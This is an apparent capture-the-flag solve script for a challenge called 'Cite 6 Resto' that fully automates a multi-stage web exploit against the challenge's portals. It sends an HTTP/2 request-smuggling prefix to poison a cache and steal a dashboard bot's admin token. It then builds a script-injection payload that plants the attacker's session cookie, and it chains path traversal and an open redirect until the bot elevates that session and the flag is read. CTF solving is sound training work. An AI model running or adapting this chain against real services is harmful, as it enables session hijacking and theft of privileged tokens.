#!/usr/bin/env python3
"""Solve Cite 6 Resto from a fresh instance.

Local (docker-compose handout):
    python3 solve.py --portal https://localhost:9305 --staff http://localhost:9092

Deployed instance:
    python3 solve.py --portal https://<portal-host>:9305 --staff https://<staff-host>:9092
"""

import argparse
import json
import os
import re
import socket
import ssl
import sys
import time
from urllib.parse import quote, urlparse

import h2.config
import h2.connection
import h2.events
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SMUGGLED_PREFIX = b"GET /fr/api/me?a=aaa HTTP/1.1\r\nX-Pad: "

# Optional HTTP proxy for debugging (e.g. Burp)
PROXY_URL = None


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def parse_target(url):
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        fail(f"unsupported endpoint: {url}")
    tls = parsed.scheme == "https"
    port = parsed.port or (443 if tls else 80)
    return parsed.hostname, port, tls


def _connect_via_proxy(proxy_url, target_host, target_port, timeout):
    """HTTP CONNECT tunnel through Burp/proxy, returns a connected socket."""
    p = urlparse(proxy_url)
    ph, pp = p.hostname, p.port or 8080
    sock = socket.create_connection((ph, pp), timeout=timeout)
    sock.settimeout(timeout)
    connect_req = (
        f"CONNECT {target_host}:{target_port} HTTP/1.1\r\n"
        f"Host: {target_host}:{target_port}\r\n"
        f"Proxy-Connection: Keep-Alive\r\n\r\n"
    ).encode()
    sock.sendall(connect_req)
    resp = b""
    while b"\r\n\r\n" not in resp:
        chunk = sock.recv(4096)
        if not chunk:
            break
        resp += chunk
    if b" 200 " not in resp.split(b"\r\n", 1)[0]:
        sock.close()
        fail(f"proxy CONNECT failed: {resp[:120]!r}")
    return sock


def h2_request(url, method, path, headers=None, body=b"", authority=None, timeout=15):
    host, port, tls = parse_target(url)
    config = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    conn = h2.connection.H2Connection(config=config)

    if PROXY_URL:
        # tunnel through Burp (CONNECT), then do TLS+h2 inside tunnel
        sock = _connect_via_proxy(PROXY_URL, host, port, timeout)
    else:
        sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)

    if tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        context.set_alpn_protocols(["h2"])
        sock = context.wrap_socket(sock, server_hostname=host)
        if sock.selected_alpn_protocol() != "h2":
            fail("server did not negotiate h2")

    try:
        conn.initiate_connection()
        sock.sendall(conn.data_to_send())

        stream_id = conn.get_next_available_stream_id()
        request_headers = [
            (":method", method),
            (":path", path),
            (":scheme", "https" if tls else "http"),
            (":authority", authority or host),
        ]
        for key, value in (headers or []):
            request_headers.append((key.lower(), value))
        if body and not any(k == "content-length" for k, _ in request_headers):
            request_headers.append(("content-length", str(len(body))))

        conn.send_headers(stream_id, request_headers, end_stream=(len(body) == 0))
        if body:
            max_frame = conn.max_outbound_frame_size
            for offset in range(0, len(body), max_frame):
                chunk = body[offset:offset + max_frame]
                last = offset + max_frame >= len(body)
                conn.send_data(stream_id, chunk, end_stream=last)
        sock.sendall(conn.data_to_send())

        status = None
        response_headers = []
        response_body = b""
        ended = False
        while not ended:
            data = sock.recv(65535)
            if not data:
                break
            for event in conn.receive_data(data):
                if isinstance(event, h2.events.ResponseReceived):
                    for key, value in event.headers:
                        if key == ":status":
                            status = int(value)
                        elif not key.startswith(":"):
                            response_headers.append((key, value))
                elif isinstance(event, h2.events.DataReceived):
                    response_body += event.data
                    conn.acknowledge_received_data(event.flow_controlled_length, event.stream_id)
                elif isinstance(event, (h2.events.StreamEnded, h2.events.StreamReset)):
                    ended = True
            out = conn.data_to_send()
            if out:
                sock.sendall(out)
        return status, response_headers, response_body
    finally:
        sock.close()


def steal_bot_token(portal, wait):
    """Queue a partial request, let the dashboard bot complete it, read the cache."""
    for attempt in range(1, 4):
        print(f"[*] stage 1 attempt {attempt}: queueing request on the shared upstream")
        h2_request(
            portal,
            "POST",
            "/feedback",
            headers=[
                ("content-type", "application/x-www-form-urlencoded"),
                ("content-length", "0"),
            ],
            body=SMUGGLED_PREFIX,
            authority="resto.cite6.local",
        )
        time.sleep(wait + 2)
        status, headers, body = h2_request(
            portal,
            "GET",
            "/fr/api/me?a=aaa",
            authority="resto.cite6.local",
        )
        cache = dict((k.lower(), v) for k, v in headers).get("x-cache-status", "?")
        print(f"[*] /fr/api/me?a=aaa -> {status} cache={cache}")
        if status == 200:
            try:
                data = json.loads(body)
            except ValueError:
                data = {}
            if data.get("role") == "admin" and data.get("token"):
                print(f"[+] support token: {data['token']}")
                return data["token"]
        time.sleep(1)
    fail("could not recover the bot token; retry when the instance is settled")


def solve(args):
    portal = args.portal.rstrip("/")
    staff = args.staff.rstrip("/")

    token = steal_bot_token(portal, args.wait)

    s = requests.Session()
    s.verify = False
    if PROXY_URL:
        s.proxies = {"http": PROXY_URL, "https": PROXY_URL}

    r = s.get(f"{staff}/portal", timeout=15)
    r.raise_for_status()
    sid = s.cookies.get("sid")
    if not sid:
        fail("staff portal did not issue a sid")
    print(f"[+] attacker sid: {sid}")

    r = s.post(f"{staff}/portal", data={"token": token}, timeout=15)
    if "Token accepted" not in r.text:
        fail(f"support token rejected: {r.status_code}")

    # Build the status-page XSS URL (bot-reachable origin).
    # IMPORTANT (final bot): bot triggers try_bot_login() on any URL containing
    # "/status". If the login page URL contains "/status" (inside return_to), the
    # bot calls /bot/login early and rotates CSRF, breaking form login (400).
    # Trick: use /%73tatus in the URL (Chromium keeps it encoded, so login URL has
    # no literal "/status") and have the XSS replaceState() to "/status..." so the
    # bot triggers try_bot_login on the actual status page.
    status_base = args.status_url.rstrip("/")
    xss_payload = (
        f"<script>document.cookie='sid={sid};path=/';"
        f"history.replaceState(0,0,'/status?x=1')</script>"
    )
    status_xss_url = status_base + "/%73tatus?msg=" + quote(xss_payload, safe="")
    print(f"[+] status xss url: {status_xss_url}")

    # Create ticket (URL can be benign/allowed; the real payload is in return_to)
    r = s.post(
        f"{staff}/tickets",
        data={"token": token, "title": "status page", "body": "review", "url": status_base + "/status"},
        timeout=15,
    )
    if r.status_code != 200:
        fail(f"ticket creation failed: {r.status_code} {r.text[:200]}")
    match = re.search(r"Ticket #(\d+)", r.text)
    if not match:
        fail("could not read the new ticket id")
    ticket_id = match.group(1)
    print(f"[+] ticket #{ticket_id}")

    # Crafted review ref (id=../../ idea / path traversal + open redirect + XSS):
    # bot visits APP_URL/tickets/{ref} -> normalizes to /login?return_to=...
    # bot logs in (login URL has no literal "/status" because of %73tatus) ->
    # staff redirects (open redirect) to status XSS URL -> XSS plants sid cookie
    # (session fixation) and replaceState() makes URL contain "/status" -> bot
    # auto-calls /bot/login with FLAG and upgrades that sid to admin.
    ticket_ref = f"{ticket_id}/../../login?return_to={quote(status_xss_url, safe='')}"
    print(f"[+] ticket_ref (path traversal): {ticket_ref}")

    r = s.post(
        f"{staff}/reviews/submit",
        data={"token": token, "id": ticket_ref},
        timeout=15,
    )
    if r.status_code != 200 or "Review requested" not in r.text:
        fail(f"review submission failed: {r.status_code} {r.text[:200]}")
    print(f"[+] review submitted")

    deadline = time.time() + 90
    while time.time() < deadline:
        r = s.get(f"{staff}/vault", timeout=15)
        if r.status_code == 200:
            match = re.search(r"Alphactf\{[^}]+\}", r.text)
            if match:
                print(f"[+] flag: {match.group(0)}")
                return
            print(f"[+] vault: {r.text[:200]}")
            return
        time.sleep(2)
    fail("vault stayed locked; the bot may not have processed the review")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--portal", required=True, help="reservation portal (HTTP/2 endpoint)")
    parser.add_argument("--staff", required=True, help="staff portal base URL")
    parser.add_argument("--wait", type=float, default=5.0, help="seconds to wait for the dashboard bot")
    parser.add_argument(
        "--status-url",
        default="http://127.0.0.1:8080",
        help="reservation origin used by the in-pod bot for /status and /bot/login (default: internal nginx)",
    )
    parser.add_argument(
        "--proxy",
        default=os.environ.get("BURP_PROXY", ""),
        help="Optional HTTP proxy (e.g. Burp); defaults to $BURP_PROXY or disabled.",
    )
    args = parser.parse_args()

    global PROXY_URL
    PROXY_URL = args.proxy.strip() if args.proxy else None
    if PROXY_URL:
        # also set env for any libs that respect it
        os.environ["HTTP_PROXY"] = PROXY_URL
        os.environ["HTTPS_PROXY"] = PROXY_URL
        os.environ["http_proxy"] = PROXY_URL
        os.environ["https_proxy"] = PROXY_URL
        print(f"[*] proxying via {PROXY_URL}")

    solve(args)


if __name__ == "__main__":
    main()
